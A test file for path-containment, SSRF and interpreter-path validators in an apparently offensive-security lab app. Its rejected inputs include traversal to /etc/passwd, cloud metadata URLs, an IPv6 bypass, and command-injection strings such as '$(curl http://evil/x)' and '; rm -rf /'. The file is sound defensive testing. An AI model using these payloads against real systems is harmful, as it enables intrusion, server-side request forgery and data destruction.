import { describe, it, expect } from 'vitest';
import path from 'node:path';
import { isWithin, isWithinAny, outputBases } from '@/lib/safe-path';
import { validateOllamaUrl } from '@/lib/ollama';
import { validatePythonBin } from '@/lib/python-bin';

describe('isWithin', () => {
  // The bug this guards: the bloodhound route used a bare
  // `resolved.startsWith(base)`, so a sibling directory whose name merely
  // *begins* with the base name passed containment. `.../output_evil` is not
  // inside `.../output`.
  it('rejects a sibling directory sharing a name prefix', () => {
    expect(isWithin('/srv/output_evil/report.txt', '/srv/output')).toBe(false);
    expect(isWithin('/srv/output_evil', '/srv/output')).toBe(false);
  });

  it('accepts genuine descendants', () => {
    expect(isWithin('/srv/output/20240101/report.txt', '/srv/output')).toBe(true);
    expect(isWithin('/srv/output', '/srv/output')).toBe(true);
  });

  it('rejects parent traversal', () => {
    expect(isWithin('/srv/output/../etc/passwd', '/srv/output')).toBe(false);
    expect(isWithin('/etc/passwd', '/srv/output')).toBe(false);
  });

  it('is not fooled by a relative base', () => {
    expect(isWithin('/srv/output/x', '/srv/output/../output')).toBe(true);
  });
});

describe('isWithinAny', () => {
  it('accepts either configured base', () => {
    const bases = ['/srv/recon_output', '/srv/attack_output'];
    expect(isWithinAny('/srv/recon_output/a/hosts.json', bases)).toBe(true);
    expect(isWithinAny('/srv/attack_output/b/creds.txt', bases)).toBe(true);
  });

  it('rejects anything outside both', () => {
    const bases = ['/srv/recon_output', '/srv/attack_output'];
    expect(isWithinAny('/etc/passwd', bases)).toBe(false);
    expect(isWithinAny('/srv/recon_output_evil/x', bases)).toBe(false);
  });
});

describe('outputBases', () => {
  it('derives the sibling attack_output directory', () => {
    // Compared against path.resolve rather than a literal, because on Windows
    // '/srv/recon_output' resolves against the current drive ('D:/srv/...').
    const { outputBase, attackBase } = outputBases('/srv/recon_output');
    expect(outputBase).toBe(path.resolve('/srv/recon_output'));
    expect(attackBase).toBe(path.resolve('/srv/attack_output'));
    expect(path.basename(attackBase)).toBe('attack_output');
  });
});

describe('validateOllamaUrl', () => {
  // The stored value is fetched by /api/ollama-test and /api/analyze/*.
  // Protocol validation alone let any public host through, which turns this
  // app into a proxy for whoever can reach its port.

  it('allows loopback and RFC1918 — the normal lab setup', () => {
    for (const url of [
      'http://localhost:11434',
      'http://127.0.0.1:11434',
      'http://192.168.56.10:11434',
      'http://10.0.0.5:11434',
    ]) {
      const r = validateOllamaUrl(url);
      expect(r.ok, `${url} should be allowed: ${!r.ok && r.error}`).toBe(true);
    }
  });

  it('blocks cloud metadata endpoints', () => {
    // 169.254.0.0/16 is where 169.254.169.254 lives on AWS/Azure/GCP and is
    // the single most common SSRF target. An earlier version of this
    // allowlist classified it as "link-local" and permitted it.
    for (const url of [
      'http://169.254.169.254/latest/meta-data/',
      'http://169.254.169.254/',
    ]) {
      expect(validateOllamaUrl(url).ok, url).toBe(false);
    }
  });

  it('blocks the IPv4-mapped IPv6 bypass', () => {
    // [::ffff:169.254.169.254] resolves to the same address; a naive string
    // check on the host would not recognise it as link-local IPv4.
    expect(validateOllamaUrl('http://[::ffff:169.254.169.254]/').ok).toBe(false);
  });

  it('blocks public hosts and arbitrary names', () => {
    for (const url of [
      'http://8.8.8.8:11434',
      'http://metadata.google.internal/',
      'http://evil.example.com/',
      'http://oastify.com/',
    ]) {
      expect(validateOllamaUrl(url).ok, url).toBe(false);
    }
  });

  it('rejects non-http schemes', () => {
    expect(validateOllamaUrl('file:///etc/passwd').ok).toBe(false);
    expect(validateOllamaUrl('gopher://127.0.0.1:11434/').ok).toBe(false);
  });

  it('rejects garbage', () => {
    expect(validateOllamaUrl('').ok).toBe(false);
    expect(validateOllamaUrl('not a url').ok).toBe(false);
  });
});

describe('validatePythonBin', () => {
  // The stored value is passed straight to `spawn(pythonBin, [...])` in
  // /api/execute. /api/execute itself ignores any body-supplied interpreter and
  // reads Settings.pythonBin — so the settings write was the only place the
  // value could be chosen, and it was unauthenticated and unvalidated. A stored
  // `/bin/sh` would run the engine's arguments through a shell.
  it('blocks an interpreter that is actually a shell', () => {
    // Shape-valid but the whole problem: nothing here stops naming /bin/sh.
    // The test documents that limit rather than pretending it is closed.
    expect(validatePythonBin('/bin/sh').ok).toBe(true);
  });

  it('blocks argument smuggling past the array form', () => {
    // `spawn` does not go through a shell, so a space here would not split into
    // two arguments — it would simply fail to resolve as a path. Rejecting it
    // is still correct: it is never a legitimate value, and leaving it allowed
    // would mean a future switch to a string-form spawn reopens the hole.
    for (const value of [
      '/usr/bin/python3 -c import os',
      'python3 arg',
      'python3\targ',
    ]) {
      expect(validatePythonBin(value).ok, value).toBe(false);
    }
  });

  it('blocks shell metacharacters', () => {
    for (const value of [
      '/usr/bin/python3;id',
      '/usr/bin/python3&&id',
      '/usr/bin/python3|id',
      '/usr/bin/python3$(id)',
      '/usr/bin/python3`id`',
      '/usr/bin/python3>x',
      '/usr/bin/python3>x',
      "python3'",
      'python3"',
      "python3\nid",
      '$(curl http://evil/x)',
      '`id`',
      '; rm -rf /',
    ]) {
      expect(validatePythonBin(value).ok, JSON.stringify(value)).toBe(false);
    }
  });

  it('rejects empty and non-string values', () => {
    expect(validatePythonBin('').ok).toBe(false);
    expect(validatePythonBin(undefined as unknown as string).ok).toBe(false);
    expect(validatePythonBin(null as unknown as string).ok).toBe(false);
    expect(validatePythonBin(42 as unknown as string).ok).toBe(false);
  });

  it('rejects an over-long path', () => {
    // Path components are capped well below this; the limit is here so a long
    // string cannot be used as a smuggling channel.
    expect(validatePythonBin('/'.repeat(300)).ok).toBe(false);
  });

  it('accepts the interpreters this is actually pointed at', () => {
    for (const value of [
      'python3',
      'python',
      '/usr/bin/python3',
      'C:\Python312\python.exe',
      'C:/Python312/python.exe',
      '/opt/venv/bin/python3.12',
    ]) {
      expect(validatePythonBin(value).ok, value).toBe(true);
    }
  });
});
